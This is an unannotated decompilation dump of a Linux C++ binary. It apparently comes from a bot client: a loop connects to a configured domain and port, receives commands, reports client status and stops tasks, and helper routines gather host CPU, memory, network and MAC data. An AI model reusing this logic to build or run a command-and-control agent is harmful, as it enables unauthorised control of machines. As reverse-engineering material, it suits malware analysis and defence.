  vector<std::pair<unsigned_int,unsigned_short>,std::allocator<std::pair<unsigned_int,unsigned_short>>>
  *in_stack_00000004;
  int in_stack_00000008;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_40;
  undefined4 local_3c [4];
  CAutoLock local_2c [11];
  allocator<std::pair<unsigned_int,unsigned_short>> local_21;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  in_addr_t local_14;
  undefined2 local_e;
  
  CAutoLock::CAutoLock(local_2c,(CThreadMutex *)(in_stack_00000008 + 0x378),true);
  std::allocator<std::pair<unsigned_int,unsigned_short>>::allocator();
  std::
  vector<std::pair<unsigned_int,unsigned_short>,std::allocator<std::pair<unsigned_int,unsigned_short>>>
  ::vector(in_stack_00000004,&local_21);
  std::allocator<std::pair<unsigned_int,unsigned_short>>::~allocator(&local_21);
  std::set<void*,std::less<void*>,std::allocator<void*>>::begin
            ((set<void*,std::less<void*>,std::allocator<void*>> *)&local_40);
  local_3c[0] = local_40;
  do {
    std::set<void*,std::less<void*>,std::allocator<void*>>::end
              ((set<void*,std::less<void*>,std::allocator<void*>> *)&local_50);
    local_20 = local_50;
    cVar1 = std::_Rb_tree_const_iterator<void*>::operator!=
                      ((_Rb_tree_const_iterator<void*> *)local_3c,
                       (_Rb_tree_const_iterator *)&local_20);
    if (cVar1 == '\0') {
      CAutoLock::~CAutoLock(local_2c);
      return in_stack_00000004;
    }
    local_14 = 0;
    local_e = 0;
    if (g_iGatsIsFx == 0) {
      puVar2 = (undefined4 *)
               std::_Rb_tree_const_iterator<void*>::operator*
                         ((_Rb_tree_const_iterator<void*> *)local_3c);
      cVar1 = CThreadConnection::IsConnSucc((CThreadConnection *)*puVar2);
      if (cVar1 == '\x01') {
        puVar2 = (undefined4 *)
                 std::_Rb_tree_const_iterator<void*>::operator*
                           ((_Rb_tree_const_iterator<void*> *)local_3c);
        local_14 = CThreadConnection::GetTgt((CThreadConnection *)*puVar2);
        puVar2 = (undefined4 *)
                 std::_Rb_tree_const_iterator<void*>::operator*
                           ((_Rb_tree_const_iterator<void*> *)local_3c);
        local_e = CThreadConnection::GetFakeDetectPort((CThreadConnection *)*puVar2);
        goto LAB_080671a1;
      }
    }
    else {
      puVar2 = (undefined4 *)
               std::_Rb_tree_const_iterator<void*>::operator*
                         ((_Rb_tree_const_iterator<void*> *)local_3c);
      cVar1 = CThreadFXConnection::IsConnSucc((CThreadFXConnection *)*puVar2);
      if (cVar1 == '\x01') {
        puVar2 = (undefined4 *)
                 std::_Rb_tree_const_iterator<void*>::operator*
                           ((_Rb_tree_const_iterator<void*> *)local_3c);
                    /* try { // try from 0806710a to 080671fc has its CatchHandler @ 0806723b */
        local_14 = CThreadFXConnection::GetTgt((CThreadFXConnection *)*puVar2);
        puVar2 = (undefined4 *)
                 std::_Rb_tree_const_iterator<void*>::operator*
                           ((_Rb_tree_const_iterator<void*> *)local_3c);
        local_e = CThreadFXConnection::GetFakeDetectPort((CThreadFXConnection *)*puVar2);
LAB_080671a1:
        iVar3 = inet_addr("127.0.0.1");
        if (iVar3 != local_14) {
          std::make_pair<unsigned_int,unsigned_short>((uint)&local_4c,(ushort)local_14);
          local_1c = local_4c;
          local_18 = local_48;
          std::
          vector<std::pair<unsigned_int,unsigned_short>,std::allocator<std::pair<unsigned_int,unsigned_short>>>
          ::push_back(in_stack_00000004,(pair *)&local_1c);
        }
      }
    }
    std::_Rb_tree_const_iterator<void*>::operator++((_Rb_tree_const_iterator<void*> *)local_3c);
  } while( true );
}

// ---- RecycleConnection @ 080676ca ----

/* CManager::RecycleConnection(CThreadConnection*) */

void CManager::RecycleConnection(CThreadConnection *param_1)

{
  CThreadSignaledMessageList<CThreadConnection>::MessageSend(param_1 + 0xf0);
  return;
}

// ---- ConnectionProcess @ 08067952 ----

/* CManager::ConnectionProcess(int, bool&, void*) */

undefined4 __thiscall
CManager::ConnectionProcess(CManager *this,int param_1,bool *param_2,void *param_3)

{
  char cVar1;
  uint uVar2;
  void *pvVar3;
  int local_24;
  vector<char,std::allocator<char>> local_20 [15];
  allocator<char> local_11;
  uint local_10;
  uint local_c;
  
  *param_2 = true;
  MakeInitResponse(this);
  std::allocator<char>::allocator();
  std::vector<char,std::allocator<char>>::vector(local_20,&local_11);
  std::allocator<char>::~allocator(&local_11);
                    /* try { // try from 080679b0 to 08067a42 has its CatchHandler @ 08067a5c */
  uVar2 = CCommunicate::MakeSend((vector *)local_20,1,(CSerial *)(this + 0x2b4));
  local_10 = uVar2;
  pvVar3 = (void *)std::vector<char,std::allocator<char>>::operator[](local_20,0);
  local_c = CNetBase::Send(&local_24,param_1,pvVar3,uVar2,20000);
  if (local_10 == local_c) {
    do {
      do {
        local_c = RecvCommand(this,param_1,param_3);
        if ((int)local_c < 0) {
          StopTaskSelf(this);
          goto LAB_08067a4d;
        }
      } while ((int)local_c < 1);
      cVar1 = SendClientStatus(this,param_1);
    } while (cVar1 == '\x01');
LAB_08067a4d:
    *param_2 = false;
  }
  else {
    *param_2 = false;
  }
  std::vector<char,std::allocator<char>>::~vector(local_20);
  return 0xffffffff;
}

// ---- FXConnectionProcess @ 08067a96 ----

/* CManager::FXConnectionProcess(char const*, int&, bool&, void*) */

void __thiscall
CManager::FXConnectionProcess(CManager *this,char *param_1,int *param_2,bool *param_3,void *param_4)

{
  undefined4 uVar1;
  char cVar2;
  int iVar3;
  byte *pbVar4;
  char *pcVar5;
  byte *pbVar6;
  bool bVar7;
  bool bVar8;
  int local_20;
  string local_1c [4];
  int local_18;
  uint local_14;
  
  if (param_1 == (char *)0x0) {
    return;
  }
  do {
    do {
      if (0 < *param_2) {
        CNetBase::Close(*param_2);
        *param_2 = 0;
      }
      iVar3 = CNetBase::CreateSocket(6);
      *param_2 = iVar3;
    } while (*param_2 < 1);
    CDNSCache::GetIpFromDomain((char *)local_1c);
                    /* try { // try from 08067b09 to 08067c4e has its CatchHandler @ 08067c54 */
    cVar2 = std::string::empty(local_1c);
    if (cVar2 == '\0') {
      pbVar4 = (byte *)std::string::c_str(local_1c);
      uVar1 = g_iGatsPort;
      bVar7 = (undefined1 *)0xffffffef < &stack0xffffffb4;
      bVar8 = &stack0x00000000 == (undefined1 *)0x3c;
      iVar3 = 10;
      pbVar6 = &DAT_08101436;
      do {
        if (iVar3 == 0) break;
        iVar3 = iVar3 + -1;
        bVar7 = *pbVar4 < *pbVar6;
        bVar8 = *pbVar4 == *pbVar6;
        pbVar4 = pbVar4 + 1;
        pbVar6 = pbVar6 + 1;
      } while (bVar8);
      if ((!bVar7 && !bVar8) == bVar7) {
        CUtility::Sleep(1000);
      }
      else {
        local_20 = 0;
        pcVar5 = (char *)std::string::c_str(local_1c);
        local_18 = CNetBase::Connect(&local_20,*param_2,pcVar5,(ushort)uVar1,5000);
        if ((local_18 == 0) && (local_20 == 0)) {
          local_14 = CNetBase::GetSockName(*param_2);
          CConfigDoing::SetDefaultIp((CConfigDoing *)g_cnfgDoing,local_14);
          CStatBase::GetMacsIps((CStatBase *)g_statBase,local_14);
          CNetBase::SetKeepAlive(*param_2);
          CNetBase::SetSendBufSize(*param_2,0);
          ConnectionProcess(this,*param_2,param_3,param_4);
        }
      }
    }
    else {
      CUtility::Sleep(1000);
    }
    std::string::~string(local_1c);
  } while( true );
}

// ---- _M_root @ 08069a9a ----

/* std::_Rb_tree<void*, void*, std::_Identity<void*>, std::less<void*>, std::allocator<void*>
   >::_M_root() */

_Rb_tree<void*,void*,std::_Identity<void*>,std::less<void*>,std::allocator<void*>> * __thiscall
std::_Rb_tree<void*,void*,std::_Identity<void*>,std::less<void*>,std::allocator<void*>>::_M_root
          (_Rb_tree<void*,void*,std::_Identity<void*>,std::less<void*>,std::allocator<void*>> *this)

{
  return this + 8;
}

// ---- __iterator_category<std::_List_const_iterator<CThreadConnection*>> @ 08069de6 ----
/* std::iterator_traits<std::_List_const_iterator<CThreadConnection*> >::iterator_category
   std::__iterator_category<std::_List_const_iterator<CThreadConnection*>
   >(std::_List_const_iterator<CThreadConnection*> const&) */

_List_const_iterator *
std::__iterator_category<std::_List_const_iterator<CThreadConnection*>>
          (_List_const_iterator *param_1)

{
  return param_1;
}

// ---- allocator<std::_List_node<CThreadConnection*>> @ 0806a69e ----

/* std::allocator<CThreadConnection*>::allocator<std::_List_node<CThreadConnection*>
   >(std::allocator<std::_List_node<CThreadConnection*> > const&) */

void std::allocator<CThreadConnection*>::allocator<std::_List_node<CThreadConnection*>>
               (allocator *param_1)

{
  __gnu_cxx::__mt_alloc<CThreadConnection*,__gnu_cxx::__common_pool_policy<__gnu_cxx::__pool,true>>
  ::__mt_alloc();
  return;
}

// ---- __distance<std::_List_const_iterator<CThreadConnection*>> @ 0806b3bc ----

/* std::iterator_traits<std::_List_const_iterator<CThreadConnection*> >::difference_type
   std::__distance<std::_List_const_iterator<CThreadConnection*>
   >(std::_List_const_iterator<CThreadConnection*>, std::_List_const_iterator<CThreadConnection*>,
   std::input_iterator_tag) */

int std::__distance<std::_List_const_iterator<CThreadConnection*>>(void)

{
  char cVar1;
  int local_8;
  
  local_8 = 0;
  while( true ) {
    cVar1 = _List_const_iterator<CThreadConnection*>::operator!=
                      ((_List_const_iterator<CThreadConnection*> *)&stack0x00000004,
                       (_List_const_iterator *)&stack0x00000008);
    if (cVar1 == '\0') break;
    _List_const_iterator<CThreadConnection*>::operator++
              ((_List_const_iterator<CThreadConnection*> *)&stack0x00000004);
    local_8 = local_8 + 1;
  }
  return local_8;
}

// ---- distance<std::_List_const_iterator<CThreadConnection*>> @ 0806b3fc ----

/* std::iterator_traits<std::_List_const_iterator<CThreadConnection*> >::difference_type
   std::distance<std::_List_const_iterator<CThreadConnection*>
   >(std::_List_const_iterator<CThreadConnection*>, std::_List_const_iterator<CThreadConnection*>)
    */

void std::distance<std::_List_const_iterator<CThreadConnection*>>
               (undefined4 param_1,undefined4 param_2)

{
  undefined1 extraout_CH;
  undefined1 local_16;
  _List_const_iterator local_15 [17];
  
  __iterator_category<std::_List_const_iterator<CThreadConnection*>>(local_15);
  __distance<std::_List_const_iterator<CThreadConnection*>>
            (param_1,param_2,CONCAT11(extraout_CH,local_16));
  return;
}

// ---- allocator<CThreadConnection*> @ 0806ba9a ----

/* std::allocator<std::_List_node<CThreadConnection*>
   >::allocator<CThreadConnection*>(std::allocator<CThreadConnection*> const&) */

void std::allocator<std::_List_node<CThreadConnection*>>::allocator<CThreadConnection*>
               (allocator *param_1)

{
  __gnu_cxx::
  __mt_alloc<std::_List_node<CThreadConnection*>,__gnu_cxx::__common_pool_policy<__gnu_cxx::__pool,true>>
  ::__mt_alloc();
  return;
}

// ---- SetPassword @ 0806e3ce ----

/* CMiniUrl::SetPassword(char const*) */

bool __thiscall CMiniUrl::SetPassword(CMiniUrl *this,char *param_1)

{
  char cVar1;
  
  cVar1 = *param_1;
  if (cVar1 == '\0') {
    std::string::operator=((string *)(this + 0xc),param_1);
  }
  return cVar1 == '\0';
}

// ---- ~CMiniHttpRes @ 0806f6c4 ----

/* CMiniHttpRes::~CMiniHttpRes() */

void __thiscall CMiniHttpRes::~CMiniHttpRes(CMiniHttpRes *this)

{
  *(undefined ***)this = &PTR__CMiniHttpRes_08101508;
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::~map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
          *)(this + 4));
  operator_delete(this);
  return;
}

// ---- ~CMiniHttpRes @ 0806f700 ----
/* CMiniHttpRes::~CMiniHttpRes() */

void __thiscall CMiniHttpRes::~CMiniHttpRes(CMiniHttpRes *this)

{
  *(undefined ***)this = &PTR__CMiniHttpRes_08101508;
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::~map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
          *)(this + 4));
  return;
}

// ---- ~CMiniHttpRes @ 0806f73c ----
/* CMiniHttpRes::~CMiniHttpRes() */

void __thiscall CMiniHttpRes::~CMiniHttpRes(CMiniHttpRes *this)

{
  *(undefined ***)this = &PTR__CMiniHttpRes_08101508;
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::~map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
          *)(this + 4));
  return;
}

// ---- ~CMiniHttpReq @ 0806f778 ----

/* CMiniHttpReq::~CMiniHttpReq() */

void __thiscall CMiniHttpReq::~CMiniHttpReq(CMiniHttpReq *this)

{
  *(undefined ***)this = &PTR__CMiniHttpReq_081014f8;
                    /* try { // try from 0806f793 to 0806f797 has its CatchHandler @ 0806f79d */
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::~map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
          *)(this + 8));
  std::string::~string((string *)(this + 4));
  operator_delete(this);
  return;
}

// ---- ~CMiniHttpReq @ 0806f7fc ----
/* CMiniHttpReq::~CMiniHttpReq() */

void __thiscall CMiniHttpReq::~CMiniHttpReq(CMiniHttpReq *this)

{
  *(undefined ***)this = &PTR__CMiniHttpReq_081014f8;
                    /* try { // try from 0806f817 to 0806f81b has its CatchHandler @ 0806f821 */
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::~map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
          *)(this + 8));
  std::string::~string((string *)(this + 4));
  return;
}

// ---- ~CMiniHttpReq @ 0806f880 ----
/* CMiniHttpReq::~CMiniHttpReq() */

void __thiscall CMiniHttpReq::~CMiniHttpReq(CMiniHttpReq *this)

{
  *(undefined ***)this = &PTR__CMiniHttpReq_081014f8;
                    /* try { // try from 0806f89b to 0806f89f has its CatchHandler @ 0806f8a5 */
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::~map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
          *)(this + 8));
  std::string::~string((string *)(this + 4));
  return;
}

// ---- CMiniHttpRes @ 0806f904 ----

/* CMiniHttpRes::CMiniHttpRes() */

void __thiscall CMiniHttpRes::CMiniHttpRes(CMiniHttpRes *this)

{
  *(undefined ***)this = &PTR__CMiniHttpRes_08101508;
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
         *)(this + 4));
  return;
}

// ---- CMiniHttpRes @ 0806f928 ----

/* CMiniHttpRes::CMiniHttpRes() */

void __thiscall CMiniHttpRes::CMiniHttpRes(CMiniHttpRes *this)

{
  *(undefined ***)this = &PTR__CMiniHttpRes_08101508;
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
         *)(this + 4));
  return;
}

// ---- Initialize @ 08070304 ----

/* CMiniHttpReq::Initialize() */

undefined4 __thiscall CMiniHttpReq::Initialize(CMiniHttpReq *this)

{
  string local_54 [7];
  allocator<char> local_4d;
  string local_4c [7];
  allocator<char> local_45;
  string local_44 [4];
  string local_40 [7];
  allocator<char> local_39;
  string local_38 [7];
  allocator<char> local_31;
  string local_30 [7];
  allocator<char> local_29;
  string local_28 [7];
  allocator<char> local_21;
  string local_20 [7];
  allocator<char> local_19;
  string local_18 [7];
  allocator<char> local_11;
  string local_10 [7];
  allocator<char> local_9;
  
  std::allocator<char>::allocator();
                    /* try { // try from 0807032a to 0807032e has its CatchHandler @ 080703ed */
  std::string::string(local_54,"Keep-Alive",&local_4d);
  std::allocator<char>::allocator();
                    /* try { // try from 08070351 to 08070355 has its CatchHandler @ 0807039c */
  std::string::string(local_4c,"Connection",&local_45);
                    /* try { // try from 08070367 to 0807036b has its CatchHandler @ 08070371 */
  SetField(this,local_4c,local_54);
                    /* try { // try from 08070392 to 08070396 has its CatchHandler @ 0807039c */
  std::string::~string(local_4c);
  std::allocator<char>::~allocator(&local_45);
                    /* try { // try from 080703cc to 080703d0 has its CatchHandler @ 080703ed */
  std::string::~string(local_54);
  std::allocator<char>::~allocator(&local_4d);
  CUserAgent::GetUserAgent();
  std::allocator<char>::allocator();
                    /* try { // try from 08070452 to 08070456 has its CatchHandler @ 0807049d */
  std::string::string(local_40,"User-Agent",&local_39);
                    /* try { // try from 08070468 to 0807046c has its CatchHandler @ 08070472 */
  SetField(this,local_40,local_44);
                    /* try { // try from 08070493 to 08070497 has its CatchHandler @ 0807049d */
  std::string::~string(local_40);
  std::allocator<char>::~allocator(&local_39);
  std::string::~string(local_44);
  std::allocator<char>::allocator();
                    /* try { // try from 080704f4 to 080704f8 has its CatchHandler @ 080705d9 */
  std::string::string(local_38,
                      "image/jpeg, application/x-ms-application, image/gif, application/xaml+xml, image/pjpeg, application/x-ms-xbap, application/vnd.ms-excel, application/vnd.ms-powerpoint, application/msword, */*"
                      ,&local_31);
  std::allocator<char>::allocator();
                    /* try { // try from 0807053d to 08070541 has its CatchHandler @ 08070588 */
  std::string::string(local_30,"Accept",&local_29);
                    /* try { // try from 08070553 to 08070557 has its CatchHandler @ 0807055d */
  SetField(this,local_30,local_38);
                    /* try { // try from 0807057e to 08070582 has its CatchHandler @ 08070588 */
  std::string::~string(local_30);
  std::allocator<char>::~allocator(&local_29);
                    /* try { // try from 080705b8 to 080705bc has its CatchHandler @ 080705d9 */
  std::string::~string(local_38);
  std::allocator<char>::~allocator(&local_31);
  std::allocator<char>::allocator();
                    /* try { // try from 0807062a to 0807062e has its CatchHandler @ 080706ed */
  std::string::string(local_28,"zh-CN",&local_21);
  std::allocator<char>::allocator();
                    /* try { // try from 08070651 to 08070655 has its CatchHandler @ 0807069c */
  std::string::string(local_20,"Accept-Language",&local_19);
                    /* try { // try from 08070667 to 0807066b has its CatchHandler @ 08070671 */
  SetField(this,local_20,local_28);
                    /* try { // try from 08070692 to 08070696 has its CatchHandler @ 0807069c */
  std::string::~string(local_20);
  std::allocator<char>::~allocator(&local_19);
                    /* try { // try from 080706cc to 080706d0 has its CatchHandler @ 080706ed */
  std::string::~string(local_28);
  std::allocator<char>::~allocator(&local_21);
  std::allocator<char>::allocator();
                    /* try { // try from 0807073e to 08070742 has its CatchHandler @ 08070801 */
  std::string::string(local_18,"gzip, deflate",&local_11);
  std::allocator<char>::allocator();
                    /* try { // try from 08070765 to 08070769 has its CatchHandler @ 080707b0 */
  std::string::string(local_10,"Accept-Encoding",&local_9);
                    /* try { // try from 0807077b to 0807077f has its CatchHandler @ 08070785 */
  SetField(this,local_10,local_18);
                    /* try { // try from 080707a6 to 080707aa has its CatchHandler @ 080707b0 */
  std::string::~string(local_10);
  std::allocator<char>::~allocator(&local_9);
                    /* try { // try from 080707e0 to 080707e4 has its CatchHandler @ 08070801 */
  std::string::~string(local_18);
  std::allocator<char>::~allocator(&local_11);
  return 0;
}

// ---- CMiniHttpReq @ 0807083e ----

/* CMiniHttpReq::CMiniHttpReq() */

void __thiscall CMiniHttpReq::CMiniHttpReq(CMiniHttpReq *this)

{
  *(undefined ***)this = &PTR__CMiniHttpReq_081014f8;
  std::string::string((string *)(this + 4));
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
         *)(this + 8));
                    /* try { // try from 08070879 to 0807087d has its CatchHandler @ 08070883 */
  Initialize(this);
  return;
}

// ---- CMiniHttpReq @ 080708c6 ----

/* CMiniHttpReq::CMiniHttpReq() */

void __thiscall CMiniHttpReq::CMiniHttpReq(CMiniHttpReq *this)

{
  *(undefined ***)this = &PTR__CMiniHttpReq_081014f8;
  std::string::string((string *)(this + 4));
  std::
  map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
  ::map((map<std::string,std::string,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
         *)(this + 8));
                    /* try { // try from 08070901 to 08070905 has its CatchHandler @ 0807090b */
  Initialize(this);
  return;
}

// ---- _M_root @ 08070c90 ----

/* std::_Rb_tree<std::string, std::pair<std::string const, std::string >,
   std::_Select1st<std::pair<std::string const, std::string > >, std::less<std::string >,
   std::allocator<std::pair<std::string const, std::string > > >::_M_root() */

_Rb_tree<std::string,std::pair<std::string_const,std::string>,std::_Select1st<std::pair<std::string_const,std::string>>,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
* __thiscall
std::
_Rb_tree<std::string,std::pair<std::string_const,std::string>,std::_Select1st<std::pair<std::string_const,std::string>>,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
::_M_root(_Rb_tree<std::string,std::pair<std::string_const,std::string>,std::_Select1st<std::pair<std::string_const,std::string>>,std::less<std::string>,std::allocator<std::pair<std::string_const,std::string>>>
          *this)

{
  return this + 8;
}

// ---- GetMemSize @ 08073122 ----

/* CStatBase::GetMemSize() */

void __thiscall CStatBase::GetMemSize(CStatBase *this)

{
  FILE *__stream;
  int local_18;
  
  __stream = fopen("/proc/meminfo","r");
  if (__stream != (FILE *)0x0) {
    fscanf(__stream,"MemTotal:         %d kB",this + 0xc);
    fclose(__stream);
    local_18 = *(int *)(this + 0xc);
    if (local_18 < 0) {
      local_18 = local_18 + 0x3ff;
    }
    *(int *)(this + 0xc) = local_18 >> 10;
  }
  return;
}

// ---- CpuUse @ 08073322 ----

/* CStatBase::CpuUse() */

int __thiscall CStatBase::CpuUse(CStatBase *this)

{
  longlong lVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint *puVar8;
  CStatBase *pCVar9;
  int local_48;
  uint local_3c [4];
  uint local_2c;
  int local_28;
  uint local_24;
  int local_20;
  FILE *local_1c;
  int local_18;
  
  local_1c = fopen("/proc/stat","r");
  if (local_1c == (FILE *)0x0) {
    local_48 = 0;
  }
  else {
    fscanf(local_1c,"cpu %llu %llu %llu %llu",local_3c,local_3c + 2,&local_2c,&local_24);
    fclose(local_1c);
    uVar2 = local_3c[0] + local_3c[2] + local_2c;
    uVar3 = uVar2 + local_24;
    uVar4 = uVar3 - *(uint *)(this + 0x14);
    uVar5 = uVar4 - *(uint *)(this + 0x1c);
    if (*(int *)(this + 0x2c) == uVar5 - *(uint *)(this + 0x24) &&
        ((((((local_3c[1] + local_3c[3] + (uint)CARRY4(local_3c[0],local_3c[2]) + local_28 +
              (uint)CARRY4(local_3c[0] + local_3c[2],local_2c) + local_20 +
             (uint)CARRY4(uVar2,local_24)) - *(int *)(this + 0x18)) -
           (uint)(uVar3 < *(uint *)(this + 0x14))) - *(int *)(this + 0x20)) -
         (uint)(uVar4 < *(uint *)(this + 0x1c))) - *(int *)(this + 0x28)) -
        (uint)(uVar5 < *(uint *)(this + 0x24)) == *(int *)(this + 0x30)) {
      puVar8 = local_3c;
      pCVar9 = this + 0x14;
      for (iVar6 = 8; iVar6 != 0; iVar6 = iVar6 + -1) {
        *(uint *)pCVar9 = *puVar8;
        puVar8 = puVar8 + 1;
        pCVar9 = pCVar9 + 4;
      }
      local_48 = 100;
    }
    else {
      lVar1 = (ulonglong)(local_24 - *(uint *)(this + 0x2c)) * 100;
      uVar2 = local_3c[0] + local_3c[2] + local_2c;
      uVar3 = uVar2 + local_24;
      uVar4 = uVar3 - *(uint *)(this + 0x14);
      uVar5 = uVar4 - *(uint *)(this + 0x1c);
      uVar7 = uVar5 - *(uint *)(this + 0x24);
      local_48 = __udivdi3((int)lVar1,
                           (int)((ulonglong)lVar1 >> 0x20) +
                           ((local_20 - *(int *)(this + 0x30)) -
                           (uint)(local_24 < *(uint *)(this + 0x2c))) * 100,
                           uVar7 - *(uint *)(this + 0x2c),
                           ((((((((local_3c[1] + local_3c[3] + (uint)CARRY4(local_3c[0],local_3c[2])
                                   + local_28 + (uint)CARRY4(local_3c[0] + local_3c[2],local_2c) +
                                   local_20 + (uint)CARRY4(uVar2,local_24)) - *(int *)(this + 0x18))
                                - (uint)(uVar3 < *(uint *)(this + 0x14))) - *(int *)(this + 0x20)) -
                              (uint)(uVar4 < *(uint *)(this + 0x1c))) - *(int *)(this + 0x28)) -
                            (uint)(uVar5 < *(uint *)(this + 0x24))) - *(int *)(this + 0x30)) -
                           (uint)(uVar7 < *(uint *)(this + 0x2c)));
      local_48 = 100 - local_48;
      local_18 = local_48;
      puVar8 = local_3c;
      pCVar9 = this + 0x14;
      for (iVar6 = 8; iVar6 != 0; iVar6 = iVar6 + -1) {
        *(uint *)pCVar9 = *puVar8;
        puVar8 = puVar8 + 1;
        pCVar9 = pCVar9 + 4;
      }
    }
  }
  return local_48;
}

// ---- GetNetBytes @ 08073cca ----

/* CStatBase::GetNetBytes() */

undefined8 CStatBase::GetNetBytes(void)

{
  size_t __n;
  void *__s;
  char *pcVar1;
  int iVar2;
  bool bVar3;
  uint local_b4;
  int local_b0;
  undefined1 auStack_a0 [4];
  undefined1 auStack_9c [4];
  undefined1 auStack_98 [4];
  undefined1 auStack_94 [4];
  undefined1 auStack_90 [4];
  undefined1 auStack_8c [4];
  undefined1 auStack_88 [8];
  undefined1 auStack_80 [4];
  undefined1 auStack_7c [4];
  undefined1 auStack_78 [4];
  undefined1 auStack_74 [4];
  undefined1 auStack_70 [4];
  undefined1 auStack_6c [4];
  undefined1 auStack_68 [4];
  undefined1 local_64 [32];
  uint local_44;
  int local_40;
  uint local_3c;
  int local_38;
  string local_34 [4];
  vector<char,std::allocator<char>> local_30 [15];
  allocator<char> local_21;
  FILE *local_20;
  uint local_1c;
  int local_18;
  
  std::vector<char,std::allocator<char>>::vector(local_30,0x200);
                    /* try { // try from 08073cf7 to 08073d94 has its CatchHandler @ 08073fae */
  local_20 = fopen("/proc/net/dev","r");
  if (local_20 == (FILE *)0x0) {
    local_b4 = 0;
    local_b0 = 0;
  }
  else {
    local_1c = 0;
    local_18 = 0;
    while (iVar2 = feof(local_20), iVar2 == 0) {
      __n = std::vector<char,std::allocator<char>>::size();
      __s = (void *)std::vector<char,std::allocator<char>>::operator[](local_30,0);
      memset(__s,0,__n);
      iVar2 = std::vector<char,std::allocator<char>>::size();
      pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_30,0);
      fgets(pcVar1,iVar2 + -1,local_20);
      std::allocator<char>::allocator();
      pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_30,0);
                    /* try { // try from 08073dc6 to 08073dca has its CatchHandler @ 08073dd0 */
      std::string::string(local_34,pcVar1,&local_21);
      std::allocator<char>::~allocator(&local_21);
                    /* try { // try from 08073e13 to 08073e32 has its CatchHandler @ 08073f3f */
      iVar2 = std::string::find(local_34,"eth",0);
      if ((iVar2 == -1) && (iVar2 = std::string::find(local_34,"em",0), iVar2 == -1)) {
        bVar3 = true;
      }
      else {
        bVar3 = false;
      }
      if (!bVar3) {
        local_3c = 0;
        local_38 = 0;
        local_44 = 0;
        local_40 = 0;
        pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_30,0);
        sscanf(pcVar1,"%7s %llu %lu %lu %lu %lu %lu %lu %lu %llu %lu %lu %lu %lu %lu %lu %lu",
               local_64,&local_3c,auStack_80,auStack_7c,auStack_78,auStack_74,auStack_70,auStack_6c,
               auStack_68,&local_44,auStack_a0,auStack_9c,auStack_98,auStack_94,auStack_90,
               auStack_8c,auStack_88);
        bVar3 = CARRY4(local_1c,local_3c + local_44);
        local_1c = local_1c + local_3c + local_44;
        local_18 = local_18 + local_38 + local_40 + (uint)CARRY4(local_3c,local_44) + (uint)bVar3;
      }
                    /* try { // try from 08073f69 to 08073f96 has its CatchHandler @ 08073fae */
      std::string::~string(local_34);
    }
    fclose(local_20);
    local_b4 = local_1c;
    local_b0 = local_18;
  }
  std::vector<char,std::allocator<char>>::~vector(local_30);
  return CONCAT44(local_b0,local_b4);
}

// ---- InitCpuUse @ 0807418c ----

/* CStatBase::InitCpuUse() */

void __thiscall CStatBase::InitCpuUse(CStatBase *this)

{
  size_t __n;
  void *__s;
  char *pcVar1;
  int iVar2;
  vector<char,std::allocator<char>> local_18 [12];
  FILE *local_c;
  
  std::vector<char,std::allocator<char>>::vector(local_18,0x100);
                    /* try { // try from 080741b4 to 080742ee has its CatchHandler @ 080742f4 */
  local_c = fopen("/proc/cpuinfo","r");
  if (local_c == (FILE *)0x0) {
    local_c = (FILE *)0x0;
  }
  else {
    while (iVar2 = feof(local_c), iVar2 == 0) {
      __n = std::vector<char,std::allocator<char>>::size();
      __s = (void *)std::vector<char,std::allocator<char>>::operator[](local_18,0);
      memset(__s,0,__n);
      iVar2 = std::vector<char,std::allocator<char>>::size();
      pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_18,0);
      fgets(pcVar1,iVar2 + -1,local_c);
      pcVar1 = (char *)std::vector<char,std::allocator<char>>::operator[](local_18,0);
      pcVar1 = strstr(pcVar1,"processor");
      if (pcVar1 != (char *)0x0) {
        *(int *)(this + 8) = *(int *)(this + 8) + 1;
      }
    }
    fclose(local_c);
    local_c = fopen("/proc/stat","r");
    if (local_c != (FILE *)0x0) {
      fscanf(local_c,"cpu %llu %llu %llu %llu",this + 0x14,this + 0x1c,this + 0x24,this + 0x2c);
      fclose(local_c);
    }
  }
  std::vector<char,std::allocator<char>>::~vector(local_18);
  return;
}

// ---- GetGateMac @ 0807432c ----

/* CStatBase::GetGateMac() */

void __thiscall CStatBase::GetGateMac(CStatBase *this)

{
  size_t __n;
  void *__s;
